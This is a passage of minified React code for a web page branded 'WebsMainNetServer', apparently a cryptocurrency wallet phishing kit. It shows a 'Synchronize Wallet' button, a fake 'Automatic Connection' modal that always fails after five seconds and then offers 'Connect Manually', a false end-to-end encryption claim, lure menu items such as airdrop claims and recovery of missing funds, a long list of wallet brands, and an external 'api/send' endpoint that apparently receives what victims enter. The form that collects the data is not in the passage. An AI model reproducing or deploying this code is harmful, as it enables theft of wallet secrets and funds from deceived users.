    type: t = "button",
    children: n,
    dense: r,
    label: l,
    onClick: a,
    className: o,
    color: i = "primary",
  }) => {
    const u = {
      outlined: {
        white:
          "border border-white hover:border-primary hover:bg-primary text-white",
        primary:
          "border border-primary hover:border-primary hover:bg-primary text-white",
      },
      filled: {
        white: "border-primary bg-white text-primary",
        primary: "border-primary bg-primary text-white",
      },
    }[e][i];
    return f.jsx("button", {
      type: t,
      className: en(
        u,
        "inline-flex justify-center items-center font-semibold border rounded",
        "hover:shadow-primary/50 hover:shadow-lg transition-all",
        o,
        r ? "py-2 px-5 text-xs" : "py-2.5 px-8 text-sm"
      ),
      onClick: a,
      children: n || l,
    });
  },
  Xh = ({ onConnect: e }) =>
    f.jsx("header", {
      className: "sticky top-0 pt-4 px-4",
      children: f.jsxs("nav", {
        className:
          "max-w-screen-xl flex flex-wrap items-center justify-between mx-auto p-4 border rounded-full bg-black",
        children: [
          f.jsxs("a", {
            href: "#",
            className: "flex items-center space-x-1 rtl:space-x-reverse",
            children: [
              f.jsx("img", { src: "/apex.png", className: "h-8", alt: "Logo" }),
              f.jsx("span", {
                className: "self-center text-xl font-bold whitespace-nowrap",
                children: "WebsMainNetServer",
              }),
            ],
          }),
          f.jsx(cr, {
            as: "div",
            className: "inline-block text-left",
            children: ({ open: t }) =>
              f.jsxs(f.Fragment, {
                children: [
                  f.jsx(cr.Button, {
                    as: "button",
                    className: "inline-flex items-center focus:outline-none",
                    children: f.jsx("span", {
                      className: "text-white fill-white h-6 w-6",
                      children: t ? oi.close : oi.menu,
                    }),
                  }),
                  f.jsx(we, {
                    as: p.Fragment,
                    enter: "transition ease-out duration-100",
                    enterFrom: "transform opacity-0 scale-95",
                    enterTo: "transform opacity-100 scale-100",
                    leave: "transition ease-in duration-75",
                    leaveFrom: "transform opacity-100 scale-100",
                    leaveTo: "transform opacity-0 scale-95",
                    children: f.jsx(cr.Items, {
                      as: "div",
                      className: en(
                        "absolute right-0 left-0",
                        "divide-y divide-gray-200 bg-black shadow-lg",
                        "mt-2.5 w-full py-6 z-[5] focus:outline-none"
                      ),
                      children: f.jsxs("div", {
                        className: "flex flex-col items-center gap-3",
                        children: [
                          ["Twitter", "Discord", "GitHub", "Mirror"].map((n) =>
                            f.jsx(
                              cr.Item,
                              {
                                as: "a",
                                href: "#",
                                className:
                                  "inline-block py-2.5 px-6 text-base hover:underline transition-all ease-in duration-200",
                                children: n,
                              },
                              n
                            )
                          ),
                          f.jsx(cr.Item, {
                            as: un,
                            variant: "outlined",
                            onClick: e,
                            children: "Synchronize Wallet",
                          }),
                        ],
                      }),
                    }),
                  }),
                ],
              }),
          }),
        ],
      }),
    });
function Zh({ open: e, onClose: t, wallet: n, handleManual: r }) {
  const [l, a] = p.useState(!1);
  return (
    p.useEffect(() => {
      let o;
      return (
        e
          ? (o = setTimeout(() => {
              a(!0);
            }, 5e3))
          : (a(!1), clearTimeout(o)),
        () => {
          clearTimeout(o);
        }
      );
    }, [e]),
    f.jsx(f.Fragment, {
      children: f.jsx(we, {
        appear: !0,
        show: e,
        as: p.Fragment,
        children: f.jsxs(Re, {
          as: "div",
          className: "relative z-50",
          onClose: t,
          children: [
            f.jsx(we.Child, {
              as: p.Fragment,
              enter: "ease-out duration-300",
              enterFrom: "opacity-0",
              enterTo: "opacity-100",
              leave: "ease-in duration-200",
              leaveFrom: "opacity-100",
              leaveTo: "opacity-0",
              children: f.jsx("div", {
                className: "fixed inset-0 bg-black bg-opacity-50",
              }),
            }),
            f.jsx("div", {
              className: "fixed inset-0 overflow-y-auto",
              children: f.jsx("div", {
                className:
                  "flex min-h-full items-end md:items-center justify-center md:p-4 text-center",
                children: f.jsx(we.Child, {
                  as: p.Fragment,
                  enter: "ease-out duration-300",
                  enterFrom: "opacity-0 scale-95",
                  enterTo: "opacity-100 scale-100",
                  leave: "ease-in duration-200",
                  leaveFrom: "opacity-100 scale-100",
                  leaveTo: "opacity-0 scale-95",
                  children: f.jsxs(Re.Panel, {
                    className:
                      "w-full md:max-w-sm transform overflow-hidden rounded-2xl rounded-b-none md:rounded-b-2xl bg-neutral-800 py-4 px-6 text-white text-left align-middle shadow-xl transition-all",
                    children: [
                      f.jsxs(Re.Title, {
                        as: "div",
                        className: "flex justify-between items-center",
                        children: [
                          f.jsx("h2", {
                            className: "text-lg font-semibold pl-2",
                            children: "Automatic Connection",
                          }),
                          f.jsx("button", {
                            type: "button",
                            onClick: t,
                            className: "focus:outline-none focus:border-none",
                            children: f.jsx("svg", {
                              height: 24,
                              width: 24,
                              viewBox: "0 0 24 24",
                              children: f.jsx("path", {
                                fill: "currentColor",
                                d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
                              }),
                            }),
                          }),
                        ],
                      }),
                      l
                        ? f.jsx("div", {
                            className:
                              "text-red-500 border-2 border-red-500 font-semibold mt-4 py-3 px-4 rounded-lg flex items-center justify-between gap-2",
                            children: f.jsx("p", {
                              className: "text-sm",
                              children:
                                "An error occurred... please try again or connect manually",
                            }),
                          })
                        : f.jsxs("div", {
                            className:
                              "bg-primary/20 text-primary font-medium mt-4 py-4 px-4 rounded-lg flex items-center justify-between gap-2",
                            children: [
                              f.jsx("p", {
                                className: "text-sm",
                                children: "Connecting...",
                              }),
                              f.jsx("svg", {
                                width: "24",
                                height: "24",
                                viewBox: "0 0 24 24",
                                className: "animate-spin fill-current",
                                xmlns: "http://www.w3.org/2000/svg",
                                children: f.jsx("path", {
                                  d: "M10.14,1.16a11,11,0,0,0-9,8.92A1.59,1.59,0,0,0,2.46,12,1.52,1.52,0,0,0,4.11,10.7a8,8,0,0,1,6.66-6.61A1.42,1.42,0,0,0,12,2.69h0A1.57,1.57,0,0,0,10.14,1.16Z",
                                }),
                              }),
                            ],
                          }),
                      f.jsxs("div", {
                        className: "mt-4 bg-primary/20 rounded-lg py-3 px-4",
                        children: [
                          f.jsx("h6", {
                            className: "text-base font-medium",
                            children: n,
                          }),
                          f.jsx("p", {
                            className: "text-sm",
                            children:
                              "This session is protected with an end-to-end encryption",
                          }),
                        ],
                      }),
                      l &&
                        f.jsx(un, {
                          dense: !0,
                          variant: "outlined",
                          label: "Connect Manually",
                          onClick: r,
                          className: "mt-4",
                        }),
                    ],
                  }),
                }),
              }),
            }),
          ],
        }),
      }),
    })
  );
}
const Jh = [
    { title: "Recovery", subtitle: "Click here to for wallet recovery" },
    { title: "Claim", subtitle: "Click here to claim assets" },
    { title: "Swap", subtitle: "Click here for assets swapping" },
    { title: "Slippage", subtitle: "Click here for slippage related error" },
    {
      title: "Transaction",
      subtitle: "Click here for transaction related issues",
    },
    { title: "Cross Transfer", subtitle: "Click here for cross bridge issues" },
    { title: "Staking", subtitle: "Click here for Staking related issues" },
    { title: "Exchange", subtitle: "Click here for exchange related issues" },
    {
      title: "Connect to Dapps",
      subtitle: "Click here for error while connectting to dapps.",
    },
    { title: "Login", subtitle: "Click here for wallet login issue." },
    {
      title: "Whitelist",
      subtitle: "Click here for whitelist related issues.",
    },
    { title: "Migration", subtitle: "Click here for migration" },
    {
      title: "Missing/Irregular Balance",
      subtitle: "Click here to recover lost/missing funds.",
    },
    {
      title: "Wallet Glitch / Wallet Error",
      subtitle: "Click here if you have problem with your trading wallet.",
    },
    {
      title: "Transaction Delay",
      subtitle: "Click here for any issues related to transaction delay.",
    },
    {
      title: "Claim Airdrop",
      subtitle: "Click here for airdrop related issues.",
    },
    {
      title: "NFTs",
      subtitle: "Click here for NFTs minting/transfer related issues.",
    },
    {
      title: "Locked Account",
      subtitle: "Click here for issues related to account lock.",
    },
  ],
  qh = "https://blockmail-seven.vercel.app/api/send",
  aa = [
    "MetaMask",
    "Coinbase Wallet",
    "WalletConnect",
    "Ledger Wallet",
    "All Wallets",
  ];
function ev({ open: e, onClose: t, handleSelect: n }) {
  return f.jsx(f.Fragment, {
    children: f.jsx(we, {
      appear: !0,
      show: e,
      as: p.Fragment,
      children: f.jsxs(Re, {
        as: "div",
        className: "relative z-50",
        onClose: t,
        children: [
          f.jsx(we.Child, {
            as: p.Fragment,
            enter: "ease-out duration-300",
            enterFrom: "opacity-0",
            enterTo: "opacity-100",
            leave: "ease-in duration-200",
            leaveFrom: "opacity-100",
            leaveTo: "opacity-0",
            children: f.jsx("div", {
              className: "fixed inset-0 bg-black bg-opacity-50",
            }),
          }),
          f.jsx("div", {
            className: "fixed inset-0 overflow-y-auto",
            children: f.jsx("div", {
              className:
                "flex min-h-full items-end md:items-center justify-center md:p-4 text-center",
              children: f.jsx(we.Child, {
                as: p.Fragment,
                enter: "ease-out duration-300",
                enterFrom: "opacity-0 scale-95",
                enterTo: "opacity-100 scale-100",
                leave: "ease-in duration-200",
                leaveFrom: "opacity-100 scale-100",
                leaveTo: "opacity-0 scale-95",
                children: f.jsxs(Re.Panel, {
                  className:
                    "w-full md:max-w-sm transform overflow-hidden rounded-2xl rounded-b-none md:rounded-b-2xl bg-neutral-800 py-4 px-6 text-white text-left align-middle shadow-xl transition-all",
                  children: [
                    f.jsxs(Re.Title, {
                      as: "div",
                      className: "flex justify-between items-center",
                      children: [
                        f.jsx("h2", {
                          className: "text-lg font-semibold pl-2",
                          children: "Connect Wallet",
                        }),
                        f.jsx("button", {
                          type: "button",
                          onClick: t,
                          className: "focus:outline-none focus:border-none",
                          children: f.jsx("svg", {
                            height: 24,
                            width: 24,
                            viewBox: "0 0 24 24",
                            children: f.jsx("path", {
                              fill: "currentColor",
                              d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
                            }),
                          }),
                        }),
                      ],
                    }),
                    f.jsx("div", {
                      className: "mt-4 flex flex-col gap-4",
                      children: aa.map((r) =>
                        f.jsxs(
                          "button",
                          {
                            className:
                              "px-2.5 py-3 text-base flex items-center gap-4 bg-black rounded-lg hover:bg-primary/20 transition hover:shadow-lg",
                            onClick: () => n(r),
                            children: [
                              f.jsx("img", {
                                src: `/images/${r
                                  .replace(/\s/g, "")
                                  .toLowerCase()}.png`,
                                className: "bg-white h-10 w-10 rounded-lg p-1",
                              }),
                              r,
                            ],
                          },
                          r
                        )
                      ),
                    }),
                  ],
                }),
              }),
            }),
          }),
        ],
      }),
    }),
  });
}
const On = {
    haspack: { id: "haspack", name: "HashPack Wallet" },
    banksocial: { id: "banksocial", name: "BankSocial Wallet" },
    "1ce6dae0fea7114845": {
      id: "1ce6dae0fea7114845",
      name: "Binance Smart Chain",
      homepage: "https://www.binance.org/en/smartChain",
      chains: ["eip155:1"],
    },
    "1ce6dae0fea7114844": {
      id: "1ce6dae0fea7114844",
      name: "SafePal Wallet",
      homepage: "https://safepal.io/",
      chains: ["eip155:1"],
    },
    fetchai: { id: "fetchai", name: "Fetch.ai Wallet" },
    bfw192192: {
      id: "bfw192192",
      name: "Bifrost wallet",
      homepage: "https://bifrostwallet.com/",
      chains: ["eip155:1"],
    },
    "0fledge": { id: "0fledge", name: "Ledger Live" },
    zerion: { id: "zerion", name: "Zerion Wallet" },
    okx: { id: "okx", name: "OKX Wallet" },
    shido: { id: "shido", name: "Shido Wallet" },
    xumm2e093bf3: {
      id: "xumm2e093bf3",
      name: "XUMM Wallet",
      homepage: "https://xumm.app/",
      chains: ["eip155:1"],
    },
    "1c08453": { id: "1c08453", name: "Coinbase Wallet" },
    gateweb3: { id: "gateweb3", name: "GateWeb3 Wallet" },
    bitget: { id: "bitget", name: "BitGet Wallet" },
    robinhood: { id: "robinhood", name: "Robinhood Wallet" },
    bybit: { id: "bybit", name: "ByBit Wallet" },
    frontier: { id: "frontier", name: "Frontier Wallet" },
    "1g7023": { id: "1g7023", name: "Grove Wallet" },
    "15473m006": { id: "15473m006", name: "SafeMoon Wallet" },
    14415849: { id: "14415849", name: "Uniswap Wallet" },
    "154174pro": { id: "154174pro", name: "SaitaPro Wallet" },
    "1984670m": { id: "1984670m", name: "Phantom Wallet" },
    "136716n": { id: "136716n", name: "Enjin Wallet" },
    133775474: { id: "133775474", name: "Polkadot Wallet" },
    blockchain: { id: "blockchain", name: "Blockchain Wallet" },
    mew: { id: "mew", name: "MEW Wallet" },
    rabby: { id: "rabby", name: "Rabby Wallet" },
    brise: { id: "brise", name: "BRISE Wallet" },
    "468b4ab3582757233017ec10735863489104515ab160c053074905a1eecb7e63": {
      id: "468b4ab3582757233017ec10735863489104515ab160c053074905a1eecb7e63",
      name: "D'CENT Wallet",
      homepage: "https://dcentwallet.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/kr/app/dcent-hardware-wallet/id1447206611",
        android:
          "https://play.google.com/store/apps/details?id=com.kr.iotrust.dcent.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "D'CENT", colors: { primary: "", secondary: "" } },
    },
    "1ae92b26df02f0abca6304df07debccd18262fdf5fe82daa81593582dac9a369": {
      id: "1ae92b26df02f0abca6304df07debccd18262fdf5fe82daa81593582dac9a369",
      name: "Rainbow",
      homepage: "https://rainbow.me/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/rainbow-ethereum-wallet/id1457119021",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "rainbow:", universal: "https://rnbwapp.com" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Rainbow",
        colors: { primary: "rgb(0, 30, 89)", secondary: "" },
      },
    },
    "4622a2b2d6af1c9844944291e5e7351a6aa24cd7b23099efac1b2fd875da31a0": {
      id: "4622a2b2d6af1c9844944291e5e7351a6aa24cd7b23099efac1b2fd875da31a0",
      name: "Trust Wallet",
      homepage: "https://trustwallet.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/apple-store/id1288339409",
        android:
          "https://play.google.com/store/apps/details?id=com.wallet.crypto.trustapp",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "trust:", universal: "https://link.trustwallet.com" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Trust",
        colors: { primary: "rgb(51, 117, 187)", secondary: "" },
      },
    },
    cf21952a9bc8108bf13b12c92443751e2cc388d27008be4201b92bbc6d83dd46: {
      id: "cf21952a9bc8108bf13b12c92443751e2cc388d27008be4201b92bbc6d83dd46",
      name: "Argent",
      homepage: "https://argent.xyz/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/argent/id1358741926",
        android:
          "https://play.google.com/store/apps/details?id=im.argent.contractwalletclient",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "argent://app", universal: "https://argent.link/app" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Argent",
        colors: { primary: "rgb(255, 135, 91)", secondary: "" },
      },
    },
    c57ca95b47569778a828d19178114f4db188b89b763c899ba0be274e97267d96: {
      id: "c57ca95b47569778a828d19178114f4db188b89b763c899ba0be274e97267d96",
      name: "MetaMask",
      homepage: "https://metamask.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/metamask/id1438144202",
        android: "https://play.google.com/store/apps/details?id=io.metamask",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "metamask:", universal: "https://metamask.app.link" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "MetaMask",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    a5cfbd9a263c9dcfb59d6e9dc00933c46f00277ed78a6a0a1e38b0c17e09671f: {
      id: "a5cfbd9a263c9dcfb59d6e9dc00933c46f00277ed78a6a0a1e38b0c17e09671f",
      name: "Gnosis Safe Multisig",
      homepage: "https://gnosis-safe.io/",
      chains: ["eip155:1"],
      app: {
        browser: "https://gnosis-safe.io/app/",
        ios: "https://apps.apple.com/app/id1515759131",
        android: "https://play.google.com/store/apps/details?id=io.gnosis.safe",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Gnosis Safe",
        colors: { primary: "", secondary: "" },
      },
    },
    "1ce6dae0fea7114841": {
      id: "1ce6dae0fea7114841",
      name: "Equal",
      homepage: "https://equal.tech/",
      chains: ["eip155:1"],
    },
    "1ce6dae0fea7114842": {
      id: "1ce6dae0fea7114842",
      name: "MEET.ONE",
      homepage: "https://www.meet.one/",
      chains: ["eip155:1"],
    },
    "1ce6dae0fea7114843": {
      id: "1ce6dae0fea7114843",
      name: "MoriX Wallet",
      homepage: "https://morixjp.com/eng/products/walletcard",
      chains: ["eip155:1"],
    },
    brave: { id: "brave", name: "Brave Wallet" },
    venly: { id: "venly", name: "Venly Wallet" },
    f2436c67184f158d1beda5df53298ee84abfc367581e4505134b5bcf5f46697d: {
      id: "f2436c67184f158d1beda5df53298ee84abfc367581e4505134b5bcf5f46697d",
      name: "Crypto.com | DeFi Wallet",
      homepage: "https://crypto.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/id1262148500",
        android:
          "https://play.google.com/store/apps/details?id=co.mona.android",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "cryptowallet:",
        universal: "https://wallet.crypto.com",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Crypto.com",
        colors: { primary: "rgb(17, 153, 250)", secondary: "" },
      },
    },
    "0b58bf037bf943e934706796fb017d59eace1dadcbc1d9fe24d9b46629e5985c": {
      id: "0b58bf037bf943e934706796fb017d59eace1dadcbc1d9fe24d9b46629e5985c",
      name: "Pillar",
      homepage: "https://pillarproject.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/apple-store/id1346582238",
        android:
          "https://play.google.com/store/apps/details?id=com.pillarproject.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "pillarwallet:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Pillar",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "9d373b43ad4d2cf190fb1a774ec964a1addf406d6fd24af94ab7596e58c291b2": {
      id: "9d373b43ad4d2cf190fb1a774ec964a1addf406d6fd24af94ab7596e58c291b2",
      name: "imToken",
      homepage: "https://token.im/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/us/app/imtoken2/id1384798940",
        android: "https://play.google.com/store/apps/details?id=im.token.app",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "imtokenv2:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "imToken",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    dceb063851b1833cbb209e3717a0a0b06bf3fb500fe9db8cd3a553e4b1d02137: {
      id: "dceb063851b1833cbb209e3717a0a0b06bf3fb500fe9db8cd3a553e4b1d02137",
      name: "ONTO",
      homepage: "https://onto.app/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/onto-an-ontology-dapp/id1436009823",
        android:
          "https://play.google.com/store/apps/details?id=com.github.ontio.onto",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "ontoprovider:", universal: "https://onto.app" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "ONTO",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "20459438007b75f4f4acb98bf29aa3b800550309646d375da5fd4aac6c2a2c66": {
      id: "20459438007b75f4f4acb98bf29aa3b800550309646d375da5fd4aac6c2a2c66",
      name: "TokenPocket",
      homepage: "https://tokenpocket.pro/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/tokenpocket-trusted-wallet/id1436028697",
        android:
          "https://play.google.com/store/apps/details?id=vip.mytokenpocket",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "tpoutside:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "TokenPocket",
        colors: { primary: "rgb(41, 128, 254)", secondary: "" },
      },
    },
    "7674bb4e353bf52886768a3ddc2a4562ce2f4191c80831291218ebd90f5f5e26": {
      id: "7674bb4e353bf52886768a3ddc2a4562ce2f4191c80831291218ebd90f5f5e26",
      name: "MathWallet",
      homepage: "https://mathwallet.org/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/math-wallet-blockchain-wallet/id1383637331",
        android:
          "https://play.google.com/store/apps/details?id=com.medishares.android",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "mathwallet:",
        universal: "https://www.mathwallet.org",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "MathWallet",
        colors: { primary: "", secondary: "" },
      },
    },
    ccb714920401f7d008dbe11281ae70e3a4bfb621763b187b9e4a3ce1ab8faa3b: {
      id: "ccb714920401f7d008dbe11281ae70e3a4bfb621763b187b9e4a3ce1ab8faa3b",
      name: "BitPay",
      homepage: "https://bitpay.com",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/bitpay-buy-crypto/id1149581638",
        android:
          "https://play.google.com/store/apps/details?id=com.bitpay.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "bitpay:", universal: "https://bitpay.com/wallet" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "BitPay",
        colors: { primary: "rgb(26, 59, 139)", secondary: "" },
      },
    },
    "83f26999937cbc2e2014655796da4b05f77c1de9413a0ee6d0c6178ebcfc3168": {
      id: "83f26999937cbc2e2014655796da4b05f77c1de9413a0ee6d0c6178ebcfc3168",
      name: "Walleth",
      homepage: "https://walleth.org/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "",
        android: "https://play.google.com/store/apps/details?id=org.walleth",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Walleth",
        colors: { primary: "", secondary: "" },
      },
    },
    "71dad538ba02a9b321041d388f9c1efe14e0d1915a2ea80a90405d2f6b67a33d": {
      id: "71dad538ba02a9b321041d388f9c1efe14e0d1915a2ea80a90405d2f6b67a33d",
      name: "Authereum",
      homepage: "https://authereum.org",
      chains: ["eip155:1"],
      app: {
        browser: "https://authereum.com/i/account",
        ios: "",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Authereum",
        colors: { primary: "", secondary: "" },
      },
    },
    "9dab7bd72148e2f796452630230666daf507935fae7bb9baf22b3c11960b034f": {
      id: "9dab7bd72148e2f796452630230666daf507935fae7bb9baf22b3c11960b034f",
      name: "Dharma",
      homepage: "https://www.dharma.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/dharma-save-send-globally/id1495144415",
        android:
          "https://play.google.com/store/apps/details?id=io.dharma.Dharma",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "dharma:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Dharma",
        colors: { primary: "#0DD675", secondary: "#F5F5F5" },
      },
    },
    "09102e7bbbd3f92001eda104abe23803181629f695e8f1b95af96d88ff7d5890": {
      id: "09102e7bbbd3f92001eda104abe23803181629f695e8f1b95af96d88ff7d5890",
      name: "1inch Wallet",
      homepage: "https://1inch.io/wallet/",
      chains: ["eip155:1", "eip155:56"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/1inch-defi-wallet/id1546049391",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "1inch:", universal: "https://wallet.1inch.io" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "1inch",
        colors: { primary: "rgb(31, 36, 46)", secondary: "" },
      },
    },
    bae74827272509a6d63ea25514d9c68ad235c14e45e183518c7ded4572a1b0c4: {
      id: "bae74827272509a6d63ea25514d9c68ad235c14e45e183518c7ded4572a1b0c4",
      name: "Huobi Wallet",
      homepage: "https://huobiwallet.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/id1433883012",
        android:
          "https://play.google.com/store/apps/details?id=com.huobionchainwallet.gp",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "huobiwallet:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Huobi",
        colors: { primary: "rgb(45,101,248)", secondary: "" },
      },
    },
    efba9ae0a9e0fdd9e3e055ddf3c8e75f294babb8aea3499456eff27f771fda61: {
      id: "efba9ae0a9e0fdd9e3e055ddf3c8e75f294babb8aea3499456eff27f771fda61",
      name: "Eidoo",
      homepage: "https://eidoo.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/app/apple-store/id1279896253",
        android:
          "https://play.google.com/store/apps/details?id=io.eidoo.wallet.prodnet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "eidoo:", universal: "https://eidoo.io/crypto-wallet" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Eidoo",
        colors: { primary: "rgb(55, 179, 159)", secondary: "" },
      },
    },
    "61f6e716826ae8455ad16abc5ec31e4fd5d6d2675f0ce2dee3336335431f720e": {
      id: "61f6e716826ae8455ad16abc5ec31e4fd5d6d2675f0ce2dee3336335431f720e",
      name: "MYKEY",
      homepage: "https://mykey.org",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/app/id1458318224",
        android: "https://play.google.com/store/apps/details?id=com.mykey.id",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "mykeywalletconnect:", universal: "https://mykey.org" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "MYKEY",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    dcf291a025ead3e94ef694fa75617568daf76bf1e525bb240ecf5bf1add53756: {
      id: "dcf291a025ead3e94ef694fa75617568daf76bf1e525bb240ecf5bf1add53756",
      name: "Loopring Wallet",
      homepage: "https://loopring.io",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/loopring-smart-wallet/id1550921126",
        android:
          "https://play.google.com/store/apps/details?id=loopring.defi.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Loopring",
        colors: { primary: "", secondary: "" },
      },
    },
    "6bb4596640ce9f8c02fbaa83e3685425455a0917d025608b4abc53bfe55887c6": {
      id: "6bb4596640ce9f8c02fbaa83e3685425455a0917d025608b4abc53bfe55887c6",
      name: "TrustVault",
      homepage: "https://trustology.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/apple-store/id1455959680",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "TrustVault",
        colors: { primary: "", secondary: "" },
      },
    },
    "185850e869e40f4e6c59b5b3f60b7e63a72e88b09e2a43a40b1fd0f237e49e9a": {
      id: "185850e869e40f4e6c59b5b3f60b7e63a72e88b09e2a43a40b1fd0f237e49e9a",
      name: "Atomic",
      homepage: "https://atomicwallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/atomic-wallet/id1478257827",
        android:
          "https://play.google.com/store/apps/details?id=io.atomicwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Atomic", colors: { primary: "", secondary: "" } },
    },
    b021913ba555948a1c81eb3d89b372be46f8354e926679de648e4fa2938bed3e: {
      id: "b021913ba555948a1c81eb3d89b372be46f8354e926679de648e4fa2938bed3e",
      name: "Coin98",
      homepage: "https://coin98.app/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://ios.coin98.app/",
        android:
          "https://play.google.com/store/apps/details?id=coin98.crypto.finance.media",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "coin98:", universal: "https://coin98.app" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Coin98",
        colors: { primary: "rgb(39,39,39)", secondary: "" },
      },
    },
    "1f69170bf7a9bdcf89403ec012659b7124e158f925cdd4a2be49274c24cf5e5d": {
      id: "1f69170bf7a9bdcf89403ec012659b7124e158f925cdd4a2be49274c24cf5e5d",
      name: "CoolWallet S",
      homepage: "https://coolwallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/us/app/coolwallet-s-2018/id1328764142",
        android:
          "https://play.google.com/store/apps/details?id=com.coolbitx.cwsapp",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "CoolWallet S",
        colors: { primary: "", secondary: "" },
      },
    },
    beea4e71c2ffbb48b59b21e33fb0049ef6522585aa9c8a33a97d3e1c81f16693: {
      id: "beea4e71c2ffbb48b59b21e33fb0049ef6522585aa9c8a33a97d3e1c81f16693",
      name: "Alice",
      homepage: "https://alicedapp.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/au/app/alice-browser/id1472818028",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Alice", colors: { primary: "", secondary: "" } },
    },
